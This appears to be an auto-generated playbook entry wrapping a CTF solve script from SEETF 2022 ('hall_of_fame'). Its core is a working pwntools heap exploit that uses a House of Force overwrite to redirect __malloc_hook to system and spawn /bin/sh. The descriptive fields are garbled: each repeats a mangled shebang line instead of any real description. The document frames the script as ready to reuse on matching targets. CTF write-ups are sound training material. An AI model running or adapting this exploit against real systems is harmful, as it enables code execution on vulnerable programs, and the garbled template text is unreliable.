# solve

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C29C2D2CD5791822`
> Repository: Social-Engineering-Experts/SEETF-2022-Public
> Original path: pwn/hall_of_fame/solve/exploit.py
> Source: https://github.com/Social-Engineering-Experts/SEETF-2022-Public/blob/68714374f3d316a6cb89357e8149f85a89c2c78c/pwn/hall_of_fame/solve/exploit.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** SEETF 2022 Public
**Difficulty:** 

## Description

!/usr/bin/env python3 export PYTHONIOENCODING=ISO_8859-1

## Concept

!/usr/bin/env python3 export PYTHONIOENCODING=ISO_8859-1

## Objective

Use the documented solve script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solve
- binary_exploitation
- Python

## Tools

python, pwntools, gdb

## Phases

### analysis: Review the documented script

!/usr/bin/env python3 export PYTHONIOENCODING=ISO_8859-1

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solve

Run the documented solve script with challenge-specific values.

```python
#!/usr/bin/env python3

from pwn import *
# export PYTHONIOENCODING=ISO_8859-1

elf = context.binary = ELF("distrib/hall_of_fame")

libc = ELF("distrib/libc-2.27.so")

gs = '''
continue
'''
def start():
    return remote("{target_ip}", 50004)
    if args.GDB:
        return gdb.debug(elf.path, gdbscript=gs)
    else:
        return process(elf.path)

def malloc(size, data):
    io.send("1\n".encode())
    io.sendafter("> ".encode("ISO_8859-1"), f"{size}\n".encode("ISO_8859-1"))
    io.sendafter("> ".encode("ISO_8859-1"), f"{data}\n".encode("ISO_8859-1"))
    io.recvuntil("> ".encode("ISO_8859-1"))

def getHeapAndPut():
    io.send("2\n".encode("ISO_8859-1"))
    io.recvuntil("The position of latest addition is at ".encode("ISO_8859-1"))
    heap = int(io.recvline(), 16)
    io.recvuntil("The position of PUTS is at ".encode("ISO_8859-1"))
    puts = int(io.recvline(), 16)
    io.recvuntil("> ".encode("ISO_8859-1"))
    return heap, puts

io = start()
io.timeout = 1
io.recvuntil("Choose>".encode("ISO_8859-1"))

### Exploit Solution ###

## HOF Primitive -> rewrite size of wilderness
malloc(24, "\x73\x74\x65\x6f"+"\x41"*20+"\xff"*8)

heap, puts = getHeapAndPut()
libc.address = int(puts) - libc.sym.puts
log.success(f"heap @ {hex(heap)}") ## Takes leaked Heap address
log.success(f"libc address @ {hex(libc.address)}") ## Takes libc address

## Calculate distance from malloc hook to heap top chunk
distance = (libc.sym.__malloc_hook - heap + 0x100)
log.info(f"distance: {distance}")

## Malloc to move the heap pointer to the malloc hook pointer location for overwrite on the next malloc
malloc(distance, "/bin/sh\0")

# Sets payload - address of system
payload = p64(libc.sym.system).decode("ISO_8859-1")
#payload = "s" * 8

## Overwrite the pointer on malloc hook which malloc will call when it is called
malloc(24, payload)

## search for /bin/sh string
#cmd = hex(next(libc.search(b"/bin/sh\0")))

## Get the address to the 2nd chunk that we allocate the command at
cmd = heap + 0x20

## Malloc called to execute system("/bin/sh")
malloc(cmd, " ")

###

io.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `Social-Engineering-Experts/SEETF-2022-Public`
- Path: `pwn/hall_of_fame/solve/exploit.py`
- Commit: `68714374f3d316a6cb89357e8149f85a89c2c78c`
- URL: https://github.com/Social-Engineering-Experts/SEETF-2022-Public/blob/68714374f3d316a6cb89357e8149f85a89c2c78c/pwn/hall_of_fame/solve/exploit.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
